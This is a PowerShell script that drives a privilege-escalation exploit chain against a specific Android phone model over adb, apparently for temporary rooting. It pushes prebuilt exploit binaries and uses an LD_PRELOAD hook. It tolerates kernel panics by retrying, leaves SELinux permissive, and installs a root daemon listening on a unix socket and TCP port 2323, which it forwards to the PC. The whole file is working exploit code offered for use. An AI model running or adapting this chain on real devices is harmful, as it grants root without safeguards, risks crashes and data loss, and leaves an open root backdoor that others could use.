# get_root.ps1 - temporary root for Nubia Z40 Pro (NX701J / MyOS14 / kernel 5.10.198)
#
# Chain: LSPrivilege CVE-2026-43499 arbitrary write
#        + libhookfd.so  (moves the victim pipes above fd 320 so the pselect route
#                         cannot dup2/close them - without it W2 verify is dead)
#        + rootd         (root daemon: unix socket /data/local/tmp/rootd.sock + tcp 2323)
#        + su            (on-device client: /data/local/tmp/su -c "cmd")
#
# Usage:  powershell -ExecutionPolicy Bypass -File .\get_root.ps1
# On phone: /data/local/tmp/su -c "id"      (from any terminal / app shell)
#
# Notes: SELinux is left permissive; root lasts until reboot. Roughly one run in
#        three hits a kernel panic and the phone reboots on its own - the script
#        waits for it to settle and retries. Unclean reboots can zero files under
#        /data/local/tmp, so every attempt re-pushes and verifies md5.

param(
    [int]$MaxTries = 6,
    [string]$Adb = 'adb',
    [string]$Serial = ''
)

$ErrorActionPreference = 'Continue'
$repoRoot = Split-Path -Parent (Split-Path -Parent $PSScriptRoot)
$tools = Join-Path $repoRoot 'prebuilt\payload_5.10.198'
if (-not $Serial) {
    $found = @()
    foreach ($l in (& $Adb devices 2>$null)) { if ($l -match '^(\S+)\s+device(\s|$)') { $found += $Matches[1] } }
    if ($found.Count -eq 0) { Write-Host '[x] no device online' -ForegroundColor Red; exit 1 }
    if ($found.Count -gt 1) { Write-Host ('[x] multiple devices online, pass -Serial <id>: ' + ($found -join ', ')) -ForegroundColor Red; exit 1 }
    $Serial = $found[0]
}

function Test-Device {
    $out = & $Adb devices 2>$null
    return [bool]($out -match "$Serial\s+device")
}

function Wait-Device([int]$timeoutSec = 300) {
    $t = 0
    while ($t -lt $timeoutSec) {
        if (Test-Device) { return $true }
        Start-Sleep -Seconds 5
        $t += 5
        & $Adb start-server 2>$null | Out-Null
    }
    return $false
}

function Sh([string]$cmd) {
    return (& $Adb -s $Serial shell $cmd 2>&1) -join "`n"
}

# wait until the phone has been up a while and the load is low: the race is
# timing sensitive and a busy boot is the main cause of panics
function Wait-Settle([int]$timeoutSec = 240) {
    $t = 0
    while ($t -lt $timeoutSec) {
        $up = Sh "cat /proc/uptime 2>/dev/null | cut -d. -f1"
        $la = Sh "cat /proc/loadavg 2>/dev/null | cut -d' ' -f1"
        $upN = 0; $laN = 99.0
        [void][int]::TryParse(($up -replace '\D', ''), [ref]$upN)
        [void][double]::TryParse(($la -replace '[^0-9.]', ''), [ref]$laN)
        if ($upN -ge 100 -and $laN -lt 2.5) { return $true }
        Start-Sleep -Seconds 10
        $t += 10
    }
    return $false
}

function Push-Verified([string]$local, [string]$remote) {
    if (-not (Test-Path $local)) { return $false }
    $want = (Get-FileHash $local -Algorithm MD5).Hash.ToLower()
    for ($k = 0; $k -lt 3; $k++) {
        & $Adb -s $Serial push $local $remote 2>&1 | Out-Null
        $got = (Sh "md5sum $remote 2>/dev/null").Trim()
        if ($got -match $want) { return $true }
        Start-Sleep -Milliseconds 300
    }
    return $false
}

Write-Host "=== NX701J temporary root ===" -ForegroundColor Cyan

for ($try = 1; $try -le $MaxTries; $try++) {
    Write-Host "[*] attempt $try/$MaxTries" -ForegroundColor Yellow
    if (-not (Wait-Device 300)) { Write-Host "[!] device offline" -ForegroundColor Red; continue }

    if (-not (Wait-Settle 240)) {
        Write-Host "[!] system still busy after boot, waiting one more minute" -ForegroundColor DarkYellow
        Start-Sleep -Seconds 60
    }

    $files = @(
        @('profile.bin',  '/data/local/tmp/profile.bin'),
        @('libhookfd.so', '/data/local/tmp/libhookfd.so'),
        @('ksud',         '/data/local/tmp/ksud'),
        @('rootd',        '/data/local/tmp/rootd'),
        @('su',           '/data/local/tmp/su'),
        @('lspriv_test',  '/data/local/tmp/lspriv_test')
    )
    $pushOk = $true
    foreach ($f in $files) {
        if (-not (Push-Verified (Join-Path $tools $f[0]) $f[1])) {
            Write-Host "[!] push failed: $($f[0])" -ForegroundColor DarkYellow
            $pushOk = $false
        }
    }
    if (-not $pushOk) { continue }

    Sh "cd /data/local/tmp; chmod 755 ksud rootd su lspriv_test; chmod 644 profile.bin libhookfd.so; sync" | Out-Null
    Sh "cd /data/local/tmp; rm -f run.log root_evidence.txt rootd.sock" | Out-Null

    Sh "cd /data/local/tmp; nohup sh -c 'LD_PRELOAD=./libhookfd.so ./lspriv_test --load-prebuilt-profile ./profile.bin > run.log 2>&1' >/dev/null 2>&1 &" | Out-Null

    $ok = $false
    for ($i = 0; $i -lt 60; $i++) {
        Start-Sleep -Seconds 5
        if (-not (Test-Device)) {
            Write-Host "[!] device dropped (kernel panic), waiting for reboot..." -ForegroundColor DarkYellow
            Wait-Device 300 | Out-Null
            break
        }
        $log = Sh "cd /data/local/tmp; tail -1 run.log 2>/dev/null"
        if ($log -match 'exploit complete|temporary root ready') { $ok = $true; break }
        if ($log -match 'Write 1 failed|profile release mismatch|bad ELF magic') { break }
    }

    if (-not $ok) { Write-Host "[!] run not completed, retrying" -ForegroundColor DarkYellow; continue }

    $ev = Sh "cd /data/local/tmp; cat root_evidence.txt 2>/dev/null"
    if ($ev -match 'uid=0') {
        # end-to-end check from the unprivileged shell, exactly what a terminal app does
        $check = Sh "/data/local/tmp/su -c 'id -u' 2>&1"
        if ($check -match '(?m)^\s*0\s*$') {
            & $Adb -s $Serial forward --remove-all 2>$null | Out-Null
            & $Adb -s $Serial forward tcp:2323 tcp:2323 2>&1 | Out-Null
            Write-Host "[+] root ready" -ForegroundColor Green
            Write-Host "    on phone : /data/local/tmp/su -c `"id`"    (or just: /data/local/tmp/su)" -ForegroundColor Green
            Write-Host "    on PC    : adb forward tcp:2323 tcp:2323  ->  127.0.0.1:2323" -ForegroundColor Green
            exit 0
        }
    }
    Write-Host "[!] exploit finished but su/rootd not ready, retrying" -ForegroundColor DarkYellow
}

Write-Host "[x] failed after $MaxTries tries. Reboot the phone and run again." -ForegroundColor Red
exit 1